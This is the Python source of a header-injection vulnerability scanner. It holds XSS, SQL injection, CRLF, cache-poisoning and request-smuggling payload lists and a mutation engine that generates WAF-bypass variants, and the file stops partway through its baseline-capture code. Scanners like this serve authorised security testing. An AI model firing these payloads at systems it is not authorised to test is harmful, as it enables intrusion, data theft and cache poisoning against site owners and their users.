#!/usr/bin/env python3
# =============================================================================
#  HeaderInjection_Detector — Agent 18  (CyArt Edition)
#  Engineer  : John | CyArt Agent Engineering Division
#  Version   : 4.3 — Reliability & Detection Fixes
#
#  FIXES IN THIS VERSION
#  ─────────────────────
#  Bug 1: --sqli N was cutting file payloads to N (double-limit).
#         Fixed: N now only limits GENERATED payloads.
#         File payloads are always fully included.
#  Bug 2: Regex [A-Za-z_]+ excluded digits in tag names.
#         Fixed: [A-Za-z0-9_]+ — [SQLI2], [XSS1] etc. now work.
#  Bug 3: No per-type breakdown shown after file load.
#         Fixed: Shows count per vuln type + first payload preview.
#
#  --payload-file format:
#    [SQLI]' OR 1=1--      ← no space needed between ] and payload
#    [SQLI] ' OR 1=1--     ← space also works
#    [XSS]<script>alert(1)</script>
#    [CRLF]%0d%0aInjected: yes
#    # comment lines are skipped
#    raw line without tag  ← treated as XSS
#
#  Agentic Model  (ref: agent_workflow.png)
#  ──────────────────────────────────────────────────────────────────────────
#  AgentRun ──performs──▶ Action ──involves──▶ Asset
#      │                      │                   │
#      └──produces──▶ Observation         Condition──describes──▶ Asset
#                                              │
#                                         ChainNode ◀──included_in── Chain
#
#  Attack Vectors :
#    ① XSS                      (Reflected · Polyglot · DOM · SSTI probe)
#    ② SQL Injection             (Error · Time-based · Union · Boolean)
#    ③ CRLF / Log Injection      (Header splitting · Log forging · Cookie inject)
#    ④ Cache Poisoning           (Host manipulation · CDN bypass · X-Forwarded)
#    ⑤ Request Smuggling         (CL.TE · TE.CL · TE.TE · Malformed TE probes)
#
#  Usage :
#    python agent.py https://target.com
#    python agent.py https://target.com --xss 5 --sqli 3 --crlf 4
#    python agent.py https://target.com --threads 5 --timeout 8
#    python agent.py https://target.com --payload-file my_payloads.txt
#    python agent.py https://target.com --output json --report results
#    python agent.py https://target.com --output txt  --report results
#    python agent.py https://target.com --headers User-Agent X-Forwarded-For
#    python agent.py https://target.com --disable sqli cache
# =============================================================================

import sys
import os
import re
import time
import json
import uuid
import argparse
import threading
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
from typing import Optional
from urllib.parse import urlparse, quote
import random

VERSION = "4.3"

_INVALID_HEADER_NAME_RE = re.compile(r"[^!#$%&'*+.^_`|~0-9A-Za-z-]")
_INVALID_HEADER_VALUE_RE = re.compile(r"^\s|[\x00-\x08\x0a-\x1f\x7f]")
_ANSI_ESCAPE_RE = re.compile(r"\x1b(?:\[[0-?]*[ -/]*[@-~]|\][^\x07]*(?:\x07|\x1b\\))?")

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    print("[!] 'requests' not found. Install with: pip install requests")
    sys.exit(1)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 1 ── ANSI DASHBOARD  (Linux terminal colours + live output)
# ─────────────────────────────────────────────────────────────────────────────

C = {
    "reset":   "\033[0m",
    "bold":    "\033[1m",
    "dim":     "\033[2m",
    "red":     "\033[91m",
    "yellow":  "\033[93m",
    "green":   "\033[92m",
    "cyan":    "\033[96m",
    "blue":    "\033[94m",
    "magenta": "\033[95m",
    "white":   "\033[97m",
    "bg_red":  "\033[41m",
    "bg_dark": "\033[100m",
}

SEV_COL = {
    "CRITICAL": C["red"],
    "HIGH":     C["yellow"],
    "MEDIUM":   C["cyan"],
    "LOW":      C["green"],
    "INFO":     C["blue"],
}

_print_lock = threading.Lock()


def safe_text(value: object, limit: int = None) -> str:
    text = _ANSI_ESCAPE_RE.sub("", str(value))
    if limit and len(text) > limit:
        text = text[:limit] + "..."
    return text


def dashboard_print(msg: str) -> None:
    """Thread-safe print to dashboard."""
    with _print_lock:
        print(msg, flush=True)


def banner() -> None:
    w = 78
    dashboard_print(f"\n{C['bold']}{C['cyan']}{'═' * w}{C['reset']}")
    dashboard_print(f"{C['bold']}{C['cyan']}  CyArt — HeaderInjection_Detector  Agent 18  v{VERSION}{C['reset']}")
    dashboard_print(f"{C['cyan']}  Engineer : John | CyArt Agent Engineering Division{C['reset']}")
    dashboard_print(f"{C['dim']}  Architecture : AgentRun → Chain → ChainNode → Action → Observation{C['reset']}")
    dashboard_print(f"{C['bold']}{C['cyan']}{'═' * w}{C['reset']}\n")


def section(title: str) -> None:
    dashboard_print(f"\n{C['bold']}{C['bg_dark']}  {title}  {C['reset']}")
    dashboard_print(f"{'─' * 78}")


def live_test(header: str, vtype: str, payload: str) -> None:
    short = safe_text(payload, 55)
    dashboard_print(
        f"  {C['dim']}[>]{C['reset']} "
        f"{C['blue']}{safe_text(header):<22}{C['reset']} "
        f"{C['magenta']}{safe_text(vtype):<24}{C['reset']} "
        f"{C['dim']}{short}{C['reset']}"
    )


def live_finding(sev: str, header: str, vtype: str, indicator: str) -> None:
    sc = SEV_COL.get(sev, C["reset"])
    dashboard_print(
        f"\n  {C['bold']}{sc}[FINDING — {sev}]{C['reset']} "
        f"{C['bold']}{vtype}{C['reset']} via {C['yellow']}{header}{C['reset']}\n"
        f"  {C['dim']}Indicator : {safe_text(indicator, 300)}{C['reset']}\n"
    )


def live_skip(header: str, reason: str) -> None:
    dashboard_print(
        f"  {C['dim']}[SKIP] {safe_text(header)} — {safe_text(reason, 90)}{C['reset']}"
    )


def live_status(msg: str) -> None:
    dashboard_print(f"  {C['cyan']}[*]{C['reset']} {safe_text(msg)}")


def live_error(msg: str) -> None:
    dashboard_print(f"  {C['red']}[!]{C['reset']} {safe_text(msg)}")


def live_ok(msg: str) -> None:
    dashboard_print(f"  {C['green']}[+]{C['reset']} {safe_text(msg)}")


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 2 ── VULNERABILITY TYPES & SEVERITY
# ─────────────────────────────────────────────────────────────────────────────

class VulnType(str, Enum):
    XSS        = "XSS"
    SQLI       = "SQLi"
    CRLF       = "CRLF/Log Injection"
    CACHE      = "Cache Poisoning"
    SMUGGLING  = "Request Smuggling"


SEVERITY: dict = {
    VulnType.XSS:       "HIGH",
    VulnType.SQLI:      "CRITICAL",
    VulnType.CRLF:      "MEDIUM",
    VulnType.CACHE:     "HIGH",
    VulnType.SMUGGLING: "HIGH",
}

SEV_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 3 ── AGENTIC DATA STRUCTURES  (mapped to agent_workflow.png)
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class Asset:
    """The thing being tested — a header on a URL."""
    url:    str
    header: str

    def __str__(self) -> str:
        return f"{self.header} @ {self.url}"


@dataclass
class Condition:
    """Detection rule — describes an Asset's vulnerability state."""
    rule_name:    str
    indicator:    str
    severity:     str
    vuln_type:    str
    confirmed:    bool = False

    def describes(self, asset: Asset) -> dict:
        return {
            "asset":     str(asset),
            "rule":      self.rule_name,
            "indicator": self.indicator,
            "severity":  self.severity,
            "vuln_type": self.vuln_type,
            "confirmed": self.confirmed,
        }


@dataclass
class Action:
    """A single HTTP request with an injected payload."""
    asset:        Asset
    vuln_type:    VulnType
    payload:      str
    headers_sent: dict = field(default_factory=dict)
    method:       str  = "GET"


@dataclass
class Observation:
    """The result produced by an Action."""
    action:           Action
    status_code:      int
    response_time:    float
    response_headers: dict
    body_length:      int
    body_snippet:     str
    detected:         bool       = False
    conditions:       list       = field(default_factory=list)

    def produces_finding(self) -> bool:
        return self.detected and len(self.conditions) > 0


@dataclass
class ChainNode:
    """One payload test — links an Action to its Observation and Conditions."""
    node_id:     str
    action:      Action
    observation: Optional[Observation] = None

    def included_in_chain(self) -> bool:
        return self.observation is not None


@dataclass
class Chain:
    """A sequence of ChainNodes for one (header, vuln_type) pair."""
    chain_id:  str
    vuln_type: VulnType
    asset:     Asset
    nodes:     list = field(default_factory=list)

    def add_node(self, node: ChainNode) -> None:
        self.nodes.append(node)

    def findings(self) -> list:
        return [n for n in self.nodes
                if n.observation and n.observation.produces_finding()]


@dataclass
class AgentRun:
    """Top-level execution context — performs all Chains."""
    run_id:    str
    target:    str
    started:   str
    baseline:  dict
    chains:    list = field(default_factory=list)

    def all_findings(self) -> list:
        findings = []
        for chain in self.chains:
            findings.extend(chain.findings())
        return findings

    def performs(self, chain: Chain) -> None:
        self.chains.append(chain)


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 4 ── BASE PAYLOAD LIBRARY
# ─────────────────────────────────────────────────────────────────────────────

BASE_XSS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "'><svg onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<body onload=alert(1)>",
    '"><script>alert(document.domain)</script>',
    "javascript:alert(1)",
    "<script>alert`1`</script>",
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
]

BASE_SQLI = [
    "' OR '1'='1' --",
    "' AND SLEEP(5) --",
    "' UNION SELECT NULL,NULL,version() --",
    "'; WAITFOR DELAY '0:0:5' --",
    "' OR EXISTS(SELECT 1 FROM information_schema.tables) --",
    "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects)) --",
    "1' AND BENCHMARK(5000000,MD5(1)) --",
    "' OR pg_sleep(5) --",
    "127.0.0.1' OR '1'='1",
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))x) --",
]

BASE_CRLF = [
    "%0d%0aX-Injected: crlf_test",
    "%0aSet-Cookie: injected=true",
    "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK",
    "value%0d%0aLog-Forged: admin_login_success",
    "%0d%0aLocation: https://evil.com",
    "\r\nX-Injected-Header: hacked",
    "valid%0d%0aInjected-Header: CyArt_Test",
    "%0d%0aSet-Cookie: admin=true; Path=/",
]

BASE_CACHE = [
    "evil.com",
    "attacker.cyart.io",
    "evil.com:80",
    "evil.com%0d%0a",
    "target.com.evil.com",
    "localhost",
    "127.0.0.1",
    "evil.com%09",
]

BASE_SMUGGLING = [
    # Transfer-Encoding manipulation probes
    "chunked",
    "chunked, identity",
    "Chunked",
    "CHUNKED",
    "chunked\x00",
    "xchunked",
    "chunked\t",
    " chunked",
    "identity, chunked",
]

BASE_PAYLOAD_MAP: dict = {
    VulnType.XSS:       BASE_XSS,
    VulnType.SQLI:      BASE_SQLI,
    VulnType.CRLF:      BASE_CRLF,
    VulnType.CACHE:     BASE_CACHE,
    VulnType.SMUGGLING: BASE_SMUGGLING,
}

# Header → likely vulnerability affinity
HEADER_AFFINITY: dict = {
    "User-Agent":              [VulnType.XSS, VulnType.SQLI, VulnType.CRLF],
    "Referer":                 [VulnType.XSS, VulnType.CRLF, VulnType.SQLI],
    "X-Forwarded-For":         [VulnType.SQLI, VulnType.CRLF, VulnType.XSS],
    "X-Forwarded-Host":        [VulnType.CACHE, VulnType.CRLF],
    "Host":                    [VulnType.CACHE],
    "Accept-Language":         [VulnType.XSS, VulnType.SQLI],
    "Accept":                  [VulnType.XSS],
    "Cookie":                  [VulnType.XSS, VulnType.SQLI],
    "Origin":                  [VulnType.CACHE, VulnType.CRLF],
    "X-Original-URL":          [VulnType.CACHE, VulnType.XSS],
    "X-Rewrite-URL":           [VulnType.CACHE, VulnType.XSS],
    "X-Custom-IP-Authorization":[VulnType.SQLI, VulnType.CRLF],
    "CF-Connecting-IP":        [VulnType.SQLI, VulnType.CRLF],
    "True-Client-IP":          [VulnType.SQLI, VulnType.CRLF],
    "Transfer-Encoding":       [VulnType.SMUGGLING],
    "Content-Length":          [VulnType.SMUGGLING],
}

DEFAULT_HEADERS = list(HEADER_AFFINITY.keys())

# Headers that need extra care
CRITICAL_HEADERS = {"Host", "Content-Length", "Transfer-Encoding"}


def normalize_header_name(raw: str) -> str:
    raw = str(raw).strip().replace("_", "-")
    return "-".join(part.capitalize() for part in raw.split("-"))


def affinity_for(header: str, affinity_map: dict = None,
                 default: list = None) -> list:
    table = affinity_map if affinity_map is not None else HEADER_AFFINITY
    if header in table:
        return table[header]
    lowered = header.lower()
    for name, types in table.items():
        if name.lower() == lowered:
            return types
    return list(VulnType) if default is None else default


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 5 ── PAYLOAD MUTATION ENGINE
#  Crafts advanced obfuscated / WAF-bypass / encoding variants
# ─────────────────────────────────────────────────────────────────────────────

class PayloadMutationEngine:
    """
    Advanced payload mutation engine.

    XSS   → polyglots, template probes, unicode escapes, base64 eval,
             mixed-case tags, null-bytes, event handler variations,
             protocol-relative URLs, CSS expressions
    SQLi  → comment-break keywords, mixed-case, space substitution,
             CHAR() encoding, hex literals, scientific notation,
             SLEEP variants, stacked queries, boolean blind obfuscation
    CRLF  → LF-only, double-encode, unicode LF, UTF-16, raw bytes
    Cache → port suffixes, fragment (#), subdomain prefix, protocol swap
    Smuggling → malformed TE values, header case variations, whitespace tricks
    """

    # ── XSS Mutations ─────────────────────────────────────────────────────────
    @staticmethod
    def _xss(p: str) -> list:
        out = []

        # 1. Full URL-encode
        out.append(quote(p, safe=""))

        # 2. Double URL-encode
        out.append(quote(quote(p, safe=""), safe=""))

        # 3. HTML entity encode < and >
        out.append(p.replace("<", "&#x3C;").replace(">", "&#x3E;"))

        # 4. Mixed-case tag names (<ScRiPt>)
        out.append(re.sub(
            r"<(/?)([a-zA-Z]+)",
            lambda m: "<" + m.group(1) + "".join(
                c.upper() if i % 2 == 0 else c.lower()
                for i, c in enumerate(m.group(2))),
            p))

        # 5. Null-byte in <script> tag
        out.append(p.replace("<script>", "<scr\x00ipt>"))

        # 6. Base64 eval (avoids "script" keyword)
        b64_payload = "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="
        out.append(f'<img src=x onerror="eval(atob(\'{b64_payload}\'))"/>')

        # 7. JS comment-break: al/**/ert(1)
        out.append(p.replace("alert", "al/**/ert"))

        # 8. Unicode escape of "alert"
        out.append(p.replace("alert", r"\u0061\u006C\u0065\u0072\u0074"))

        # 9. Hex-encoded event handler value
        out.append("<img src=x onerror=&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>")

        # 10. Tab/newline inside tag (WAF split bypass)
        out.append("<img\tsrc=x\nonerror=alert(1)>")

        # 11. SVG with encoded content
        out.append("<svg><script>&#x61;&#x6c;&#x65;&#x72;&#x74;(1)</script></svg>")

        # 12. XSS polyglot — works in HTML, JS, and attribute contexts
        out.append("jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert('xss') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('xss')//>>")

        # 13. CSS expression (IE legacy)
        out.append("<div style=expression(alert(1))>")

        # 14. Data URI
        out.append('<object data="data:text/html,<script>alert(1)</script>">')

        # 15. Template injection probes (SSTI)
        out.extend(["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}"])

        return out

    # ── SQLi Mutations ────────────────────────────────────────────────────────
    @staticmethod
    def _sqli(p: str) -> list:
        out = []
        kw = re.compile(
            r"\b(SELECT|UNION|FROM|WHERE|AND|OR|INSERT|UPDATE|DROP|SLEEP|"
            r"WAITFOR|DELAY|CONVERT|EXISTS|BENCHMARK|HAVING|ORDER|GROUP)\b",
            re.IGNORECASE)

        # 1. Inline comment-break keywords (SE/**/LECT)
        out.append(kw.sub(
            lambda m: m.group(0)[:2] + "/**/" + m.group(0)[2:], p))

        # 2. URL-encode
        out.append(quote(p, safe="'=-_"))

        # 3. Double URL-encode
        out.append(quote(quote(p, safe=""), safe=""))

        # 4. Mixed-case keywords (SeLeCt)
        out.append(kw.sub(
            lambda m: "".join(
                c.upper() if i % 2 == 0 else c.lower()
                for i, c in enumerate(m.group(0))), p))

        # 5. Space → /**/
        out.append(p.replace(" ", "/**/"))

        # 6. Space → %09 (tab)
        out.append(p.replace(" ", "%09"))

        # 7. Space → %0a (newline)
        out.append(p.replace(" ", "%0a"))

        # 8. Space → %0b (vertical tab)
        out.append(p.replace(" ", "%0b"))

        # 9. CHAR() encode string literals
        def to_char(m):
            return "CHAR(" + ",".join(str(ord(c)) for c in m.group(1)) + ")"
        out.append(re.sub(r"'([^']{1,20})'", to_char, p))

        # 10. Hex-encode string literals
        def to_hex(m):
            return "0x" + m.group(1).encode().hex()
        out.append(re.sub(r"'([^']{1,20})'", to_hex, p))

        # 11. Scientific notation in numerics (1e0 == 1)
        out.append(p.replace("=1 ", "=1e0 ").replace("'1'", "'1e0'"))

        # 12. SLEEP resilience variants
        if "SLEEP" in p.upper():
            out.append(p.replace("SLEEP(5)", "SLEEP(5)/*bypass*/"))
            out.append(p.replace("SLEEP(5)", "SLEEP(5-0)"))
            out.append(p.replace("SLEEP(5)", "SLEEP(0x5)"))
            out.append(p.replace("SLEEP(5)", "SLEEP(5.0)"))

        # 13. Stacked query suffix
        out.append(p.rstrip(" -") + "; SELECT 1 --")

        # 14. Unicode quote homoglyphs (ʼ instead of ')
        out.append(p.replace("'", "\u02bc"))

        # 15. Boolean blind variant
        out.append(p.replace("'1'='1'", "1=1"))

        return out

    # ── CRLF Mutations ────────────────────────────────────────────────────────
    @staticmethod
    def _crlf(p: str) -> list:
        out = []
        # LF only
        out.append(p.replace("%0d%0a", "%0a").replace("\r\n", "\n"))
        # Double-encode
        out.append(p.replace("%0d", "%250d").replace("%0a", "%250a"))
        # Unicode LF
        out.append(p.replace("%0a", "%c0%8a"))
        # Raw bytes
        out.append(p.replace("%0d%0a", "\r\n"))
        # Mac-style CR only
        out.append(p.replace("%0d%0a", "%0d"))
        # UTF-16 CRLF
        out.append(p.replace("%0d%0a", "%u000d%u000a"))
        # Triple-encode
        out.append(p.replace("%0d", "%25250d").replace("%0a", "%25250a"))
        # Mixed raw+encoded
        out.append(p.replace("%0d%0a", "\r%0a"))
        return out

    # ── Cache Poisoning Mutations ─────────────────────────────────────────────
    @staticmethod
    def _cache(p: str) -> list:
        out = []
        out.append(p + ":80")
        out.append(p + ":443")
        out.append(p + ":8080")
        out.append(p + "%23")                          # fragment
        out.append(p + "%0d%0aCache-Control: no-store")
        out.append("x." + p)                           # subdomain prefix
        out.append(p.replace("evil.com", "evil.com%2f%2f"))
        out.append("http://" + p)                      # protocol switch
        out.append(p + "\t")                           # tab suffix
        return out

    # ── Request Smuggling Mutations ───────────────────────────────────────────
    @staticmethod
    def _smuggling(p: str) -> list:
        out = []
        # Obfuscated Transfer-Encoding values
        out.extend([
            "chunked, identity",
            "chunked\x00",
            "Chunked",
            "CHUNKED",
            "chunked\t",
            " chunked",
            "identity, chunked",
            "xchunked",
            "chunked\n",
            "chunked\r",
            "chunked ,",
            "chunked;ext=val",
        ])
        return out

    # ── Master Dispatcher ─────────────────────────────────────────────────────
    def mutate(self, vuln_type: VulnType, payload: str) -> list:
        dispatch = {
            VulnType.XSS:       self._xss,
            VulnType.SQLI:      self._sqli,
            VulnType.CRLF:      self._crlf,
            VulnType.CACHE:     self._cache,
            VulnType.SMUGGLING: self._smuggling,
        }
        fn = dispatch.get(vuln_type)
        if fn:
            return list(dict.fromkeys([payload] + fn(payload)))
        return [payload]

    def get_all_payloads(self, vuln_type: VulnType, limit: int = None) -> list:
        """Base payloads + mutations, optionally limited to N total."""
        variants = [self.mutate(vuln_type, p)
                    for p in BASE_PAYLOAD_MAP.get(vuln_type, [])]
        result = []
        index = 0
        while any(index < len(group) for group in variants):
            for group in variants:
                if index < len(group):
                    result.append(group[index])
            index += 1
        result = list(dict.fromkeys(result))   # deduplicate
        if limit and limit > 0:
            result = result[:limit]
        return result


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 6 ── PAYLOAD FILE LOADER
#
#  Supported format:
#    [SQLI]' OR 1=1--          ← tag immediately followed by payload (no space needed)
#    [XSS] <script>alert(1)</script>   ← space after tag also works
#    [CRLF]%0d%0aInjected: yes
#    # this is a comment        ← skipped
#    raw payload no tag          ← treated as XSS
#
#  Valid tags (case-insensitive):
#    [XSS]  [SQLI]  [CRLF]  [CACHE]  [SMUGGLING]
# ─────────────────────────────────────────────────────────────────────────────

def load_payload_file(path: str) -> dict:
    """
    Load payloads from a file. Robust parser — handles:
      • No space between tag and payload:  [SQLI]' OR 1=1
      • Space after tag:                   [SQLI] ' OR 1=1
      • Tags with digits:                  [SQLI2] (mapped to SQLI)
      • Case-insensitive tags:             [sqli] [Sqli] [SQLI]
      • Comment lines starting with #
      • Blank lines (skipped)
      • BOM characters (stripped)
      • Windows CRLF line endings (stripped)
      • Meaningful trailing whitespace in payloads (preserved)
      • Tag-only and unknown-tag lines (skipped with a warning)
    Returns None when the file cannot be read.
    """
    path = os.path.abspath(os.path.expanduser(path))
    if not os.path.isfile(path):
        live_error(f"Payload file not found: {path}")
        live_error(f"  Current directory: {os.getcwd()}")
        return None

    # ── Tag → VulnType mapping (case-insensitive, digits allowed) ────────────
    tag_map = {
        "XSS":       VulnType.XSS,
        "SQLI":      VulnType.SQLI,
        "SQL":       VulnType.SQLI,
        "SQLINJ":    VulnType.SQLI,
        "CRLF":      VulnType.CRLF,
        "LOG":       VulnType.CRLF,
        "LOGINJECTION": VulnType.CRLF,
        "CACHE":     VulnType.CACHE,
        "CACHEPOISONING": VulnType.CACHE,
        "SMUGGLING": VulnType.SMUGGLING,
        "SMUGGLE":   VulnType.SMUGGLING,
        "REQUESTSMUGGLING": VulnType.SMUGGLING,
    }

    result: dict        = {vt: [] for vt in VulnType}
    parse_errors: list  = []
    line_count          = 0
    skipped_comments    = 0
    skipped_blank       = 0
    skipped_invalid     = 0
    skipped_unknown     = 0

    TAG_RE = re.compile(r"^\s*\[([A-Za-z0-9_]+)\]\s*(.*)$")
    prefix_keys = sorted(tag_map, key=len, reverse=True)

    try:
        with open(path, "r", encoding="utf-8-sig", errors="replace") as fh:
            for raw_line in fh:
                line_count += 1
                line = raw_line.rstrip("\r\n").lstrip("\ufeff")
                stripped = line.strip()

                if not stripped:
                    skipped_blank += 1
                    continue
                if stripped.startswith("#"):
                    skipped_comments += 1
                    continue

                m = TAG_RE.match(line)
                if not m:
                    result[VulnType.XSS].append(line.lstrip())
                    continue

                raw_tag = m.group(1).upper().replace("_", "")
                payload = m.group(2)

                if not payload.strip():
                    parse_errors.append(
                        f"  Line {line_count}: tag [{m.group(1)}] has no payload")
                    skipped_invalid += 1
                    continue

                vt = tag_map.get(raw_tag)
                if vt is None:
                    vt = next((tag_map[k] for k in prefix_keys
                               if raw_tag.startswith(k)), None)
                if vt is None:
                    parse_errors.append(
                        f"  Line {line_count}: unknown tag [{m.group(1)}]"
                        f" — skipped")
                    skipped_unknown += 1
                    continue

                result[vt].append(payload)

    except PermissionError:
        live_error(f"Permission denied reading: {path}")
        return None
    except Exception as exc:
        live_error(f"Error reading payload file: {exc}")
        return None

    for vt in VulnType:
        result[vt] = list(dict.fromkeys(result[vt]))

    # ── Dashboard summary ─────────────────────────────────────────────────────
    total = sum(len(v) for v in result.values())
    dashboard_print(f"\n  {C['bold']}{C['cyan']}  ── Payload File Loaded: {safe_text(path)}{C['reset']}")
    dashboard_print(f"  {C['dim']}  Lines read: {line_count} | "
                    f"Comments skipped: {skipped_comments} | "
                    f"Blank skipped: {skipped_blank} | "
                    f"Invalid skipped: {skipped_invalid} | "
                    f"Unknown-tag skipped: {skipped_unknown}{C['reset']}")
    dashboard_print(f"  {C['bold']}  Total payloads: {total}{C['reset']}")

    for vt in VulnType:
        count = len(result[vt])
        if count > 0:
            sc = SEV_COL.get(SEVERITY.get(vt, "LOW"), C["reset"])
            dashboard_print(
                f"    {sc}[{vt.value:<24}]{C['reset']} "
                f"{C['bold']}{count:>4} payloads{C['reset']} "
                f"{C['dim']}(first: {safe_text(result[vt][0], 50)}){C['reset']}"
            )

    if parse_errors:
        dashboard_print(f"\n  {C['yellow']}  Parse warnings:{C['reset']}")
        for err in parse_errors[:5]:   # show max 5 warnings
            dashboard_print(f"  {C['yellow']}{err}{C['reset']}")

    if total == 0:
        live_error("No payloads were loaded from file! Check format: [SQLI]payload")

    return result


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 7 ── HTTP CLIENT
# ─────────────────────────────────────────────────────────────────────────────

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
]


class HTTPClient:

    def __init__(self, cfg: dict):
        self.timeout    = cfg.get("timeout", 10)
        self.verify_ssl = cfg.get("verify_ssl", False)
        self._local     = threading.local()
        self.session_cookies = cfg.get("session_cookies", {})
        self.auth_headers    = cfg.get("auth_headers", {})

    def _get_session(self) -> requests.Session:
        session = getattr(self._local, "session", None)
        if session is None:
            session = requests.Session()
            adapter = requests.adapters.HTTPAdapter(
                max_retries=1,
                pool_connections=10,
                pool_maxsize=20,
            )
            session.mount("http://",  adapter)
            session.mount("https://", adapter)
            self._local.session = session
        return session

    def _base_headers(self) -> dict:
        h = {
            "User-Agent":      random.choice(USER_AGENTS),
            "Accept":          "text/html,application/xhtml+xml,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection":      "close",
        }
        h.update(self.auth_headers)
        if self.session_cookies:
            h["Cookie"] = "; ".join(f"{k}={v}"
                                    for k, v in self.session_cookies.items())
        return h

    def send(self, url: str, inject_header: str, inject_value: str,
             method: str = "GET") -> dict:
        headers = self._base_headers()
        headers[inject_header] = inject_value
        if (_INVALID_HEADER_NAME_RE.search(str(inject_header))
                or _INVALID_HEADER_VALUE_RE.search(str(inject_value))):
            return {
                "status_code": 0, "headers": {}, "body": "",
                "body_length": 0, "response_time": 0.0,
                "headers_sent": {}, "error": "INVALID_HEADER_VALUE",
            }
        start = time.monotonic()
        try:
            resp = self._get_session().request(
                method,
                url,
                headers=headers,
                timeout=self.timeout,
                verify=self.verify_ssl,
                allow_redirects=False,
            )
            elapsed = time.monotonic() - start
            body = resp.text
            return {
                "status_code":      resp.status_code,
                "headers":          dict(resp.headers),
                "body":             body,
                "body_length":      len(body),
                "response_time":    round(elapsed, 4),
                "headers_sent":     headers,
                "error":            None,
            }
        except requests.exceptions.Timeout:
            elapsed = time.monotonic() - start
            return {
                "status_code": 0, "headers": {}, "body": "",
                "body_length": 0, "response_time": round(elapsed, 4),
                "headers_sent": headers, "error": "TIMEOUT",
            }
        except Exception as exc:
            return {
                "status_code": 0, "headers": {}, "body": "",
                "body_length": 0, "response_time": 0.0,
                "headers_sent": headers, "error": str(exc),
            }


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 8 ── BASELINE ENGINE
# ─────────────────────────────────────────────────────────────────────────────

class BaselineEngine:

    def __init__(self, client: HTTPClient):
        self.client = client

    def capture(self, url: str, existing_headers: list = None) -> dict:
        """
        Deep baseline profile. Returns rich dict that analyzers use
        to diff responses against — preventing false positives.
        Also runs HeaderDiscoveryEngine to find custom/non-standard headers.
        """
        section("BASELINE CAPTURE")
        live_status(f"Sending clean request → {url}")

        resp = self.client.send(url, "User-Agent", random.choice(USER_AGENTS))

        if resp["error"] or resp["status_code"] == 0:
            live_error(f"Cannot reach {url}: {resp.get('error','unknown')}")
            return {}

        timing_samples = [resp["response_time"]]
        for _ in range(2):
            sample = self.client.send(
                url, "User-Agent", random.choice(USER_AGENTS))
            if sample["error"] is None and sample["status_code"]:
                timing_samples.append(sample["response_time"])
        baseline_time = max(timing_samples)

        body  = resp["body"]
        hdrs  = {k.lower(): v for k, v in resp["headers"].items()}

        # Security header inventory
        sec_headers_all = [
            "strict-transport-security", "content-security-policy",
            "x-frame-options", "x-content-type-options",
            "referrer-policy", "permissions-policy",
        ]
        sec_present = [h for h in sec_headers_all if h in hdrs]
        sec_missing = [h for h in sec_headers_all[:4] if h not in hdrs]

        # Stack / WAF fingerprinting
        stack_hints = [f"{k}: {hdrs[k]}" for k in
                       ("server", "x-powered-by", "x-aspnet-version",
                        "x-generator", "x-drupal-cache")
                       if k in hdrs]

        waf_hints = [k for k in
                     ("cf-ray", "x-sucuri-id", "x-cache", "x-varnish",
                      "x-akamai-transformed", "x-amz-cf-id", "server-timing")
                     if k in hdrs]

        # Detect pre-existing scripts/patterns in body
        script_tags   = re.findall(r"<script[^>]*>", body, re.IGNORECASE)
        inline_events = re.findall(r'on\w+\s*=\s*["\'][^"\']+["\']',
                                   body, re.IGNORECASE)
        form_actions  = re.findall(r'<form[^>]+action=["\']?([^"\'> ]+)',
                                   body, re.IGNORECASE)

        baseline = {
            "url":                      url,
            "status_code":              resp["status_code"],
            "response_time":            baseline_time,
            "timing_samples":           timing_samples,
            "body_length":              resp["body_length"],
            "body":                     body,
            "headers":                  resp["headers"],
            "content_type":             hdrs.get("content-type", "unknown"),
            "server":                   hdrs.get("server", "unknown"),
            "stack_hints":              stack_hints,
            "waf_cdn_hints":            waf_hints,
            "security_headers_present": sec_present,
            "security_headers_missing": sec_missing,
            "script_tag_count":         len(script_tags),
            "inline_event_count":       len(inline_events),
            "form_actions":             form_actions,
            "x_cache":                  hdrs.get("x-cache", ""),
            "captured_at":              datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "discovered_headers":       [],    # populated below
        }

        # Dashboard output — standard baseline info
        live_ok(
            f"Status={baseline['status_code']} | "
            f"Body={baseline['body_length']}B | "
            f"Time={baseline['response_time']}s | "
            f"Server={baseline['server']}"
        )
        live_ok(f"WAF/CDN detected : {waf_hints if waf_hints else 'none'}")
